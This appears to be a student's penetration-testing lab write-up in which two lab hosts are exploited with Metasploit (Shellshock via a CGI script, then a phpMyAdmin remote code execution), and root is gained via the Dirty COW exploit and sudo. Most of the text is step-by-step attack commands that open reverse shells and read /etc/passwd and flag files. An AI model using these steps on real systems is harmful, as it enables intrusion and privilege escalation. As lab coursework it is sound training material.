# Lab 11.1 - Metasploit
## METASPLOITING CUPCAKE (Revisiting Cupcake)

* In kali open two terminal windows
```
* Terminal Window 1
mkdir week11
cd week11
ping 10.0.5.23
sudo nmap -sS -vvv 10.0.5.23
sudo nmap -sC -sV 10.0.5.23 -p 22,80
```
```
* Terminal Window 2
cd week11
curl http://10.0.5.23
curl http://10.0.5.23/cgi-bin/status
```
* Googled Apache version
* https://www.exploit-db.com/exploits/34900
```
* Terminal Window 3
sudo msfconsole
use exploit/multi/http/apache_mod_cgi_bash_env_exec
show options
set RHOSTS 10.0.5.23
set TARGETURI /cgi-bin/status
show payloads
ip a
set LHOST wg0
set LPORT 443
exploit
background
sessions -i
sessions -i 1
getuid
shell
id
pwd
```
*https://blog.ropnop.com/upgrading-simple-shells-to-fully-interactive-ttys#method-1-python-pty-module
```
* Terminal Window 3 (in metasploit)
python -c 'import pty; pty.spawn("/bin/bash")'
pwd
cat /etc/passwd
uname -a
```
https://github.com/firefart/dirtycow
```
* Terminal Window 2
wget https://raw.githubusercontent.com/Firefart/dirtycow/master/dirty.c
ls
```
```
* Terminal Window 3
^c, y, you should now be in meterpreter again
upload /home/champuser/week11/dirty.c /tmp/dirty.c
shell
python -c 'import pty; pty.spawn("/bin/bash")'
cd /tmp
ls
gcc dirty.c -o exploit -lcrypt -lpthread
ls
chmod +x exploit
./exploit
^c, y
shell
python -c 'import pty; pty.spawn("/bin/bash")'
su firefart
id
cd /root
ls
cat root-flag.txt
ls /home
```

Deliverable 1.  A screenshot showing your session information from your foothold session and optionally, a screenshot showing your root shell.

<img width="554" alt="Deliverable 1" src="https://user-images.githubusercontent.com/60114072/204107077-a2e2ff6d-63c2-45bc-aac8-d35a26f1dc31.png">

## Another Target

```
* Terminal Window 1
cd week11
sudo nmap 10.0.5.28 -sV -sC
```
<img width="597" alt="Deliverable 2a" src="https://user-images.githubusercontent.com/60114072/204107701-9af82fe7-b67e-4e38-b914-759d466bf5f1.png">

* Only port 80 is open
* Apache httpd 2.4.52 is running on port 80
* https://httpd.apache.org/download.cgi
* Apache httpd 2.4.52 is the latest version of http
```
* Terminal Window 2
cd week11
curl http://10.0.5.28/phpmyadmin
```
<img width="590" alt="Deliverable 2b" src="https://user-images.githubusercontent.com/60114072/204107772-92028566-1f72-4ce6-a6e8-e234486bc1a2.png">

* Went to exploitDB, entered phpmyadmin in the search bar, found the following exploit 
* https://www.exploit-db.com/exploits/50457
<img width="980" alt="Deliverable 2c" src="https://user-images.githubusercontent.com/60114072/204107929-aeebaff8-0a73-4f14-9e69-cd5f1fea1f7e.png">

* In kali
```
* Terminal Window 3
cd week11
sudo msfconsole
back (to exit out of the exploit you were in last time)
search phpmyadmin
info 6
```

* We selected info 6 because thats the exploit we found earlier, a remote code execution discovered in 2018
<img width="764" alt="Deliverable 2d" src="https://user-images.githubusercontent.com/60114072/204108017-4e59a6d3-37dd-48dc-818e-98c780d0146f.png">

```
* Terminal Window 3
use 6
show options
set USERNAME gandalf
set PASSWORD gandalfthewhite
set RHOSTS 10.0.5.28
set TARGETURI /phpmyadmin/
set LHOST 10.0.99.40 (do ip a in another terminal window, user wg0 address)
set LPORT 4444
show options
save
```

<img width="760" alt="Deliverable 2e" src="https://user-images.githubusercontent.com/60114072/204157202-fa95df29-667d-4987-b50e-d9c3a2aec9c5.png">

```
exploit
getuid
shell
id
pwd
```

<img width="460" alt="Deliverable 2f" src="https://user-images.githubusercontent.com/60114072/204157222-66dc230e-f1f6-4d68-9042-9bc547658764.png">

```
cat /etc/os-release
```

<img width="677" alt="Deliverable 2g" src="https://user-images.githubusercontent.com/60114072/204157401-1546a59a-0e62-4fbf-a0ed-fe9a3012d1f3.png">

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
su gandalf (password = gandalfthewhite
id
uid
```

<img width="545" alt="Deliverable 2h" src="https://user-images.githubusercontent.com/60114072/204158238-50d0952c-077f-4888-8f82-ca0d26876a8e.png">

```
sudo -i
whoami
id
pwd
```

<img width="367" alt="Deliverable 2i" src="https://user-images.githubusercontent.com/60114072/204158384-5a2d0288-d277-4829-976f-12971f1163f1.png">


```
ls
cat root-flag.txt
```

<img width="359" alt="Deliverable 2j" src="https://user-images.githubusercontent.com/60114072/204158397-190a3454-6b72-4b0c-aeca-0cdeb804d603.png">

### Reflection
* This lab was different, it was interesting using metasploit via the command line, I had difficulty getting the exploit to run, but all I needed to do was to change the targetURI. It was also nice to be able to get the command line version of metasploit to work because I tried to do this last week in order to exploit nancurunir.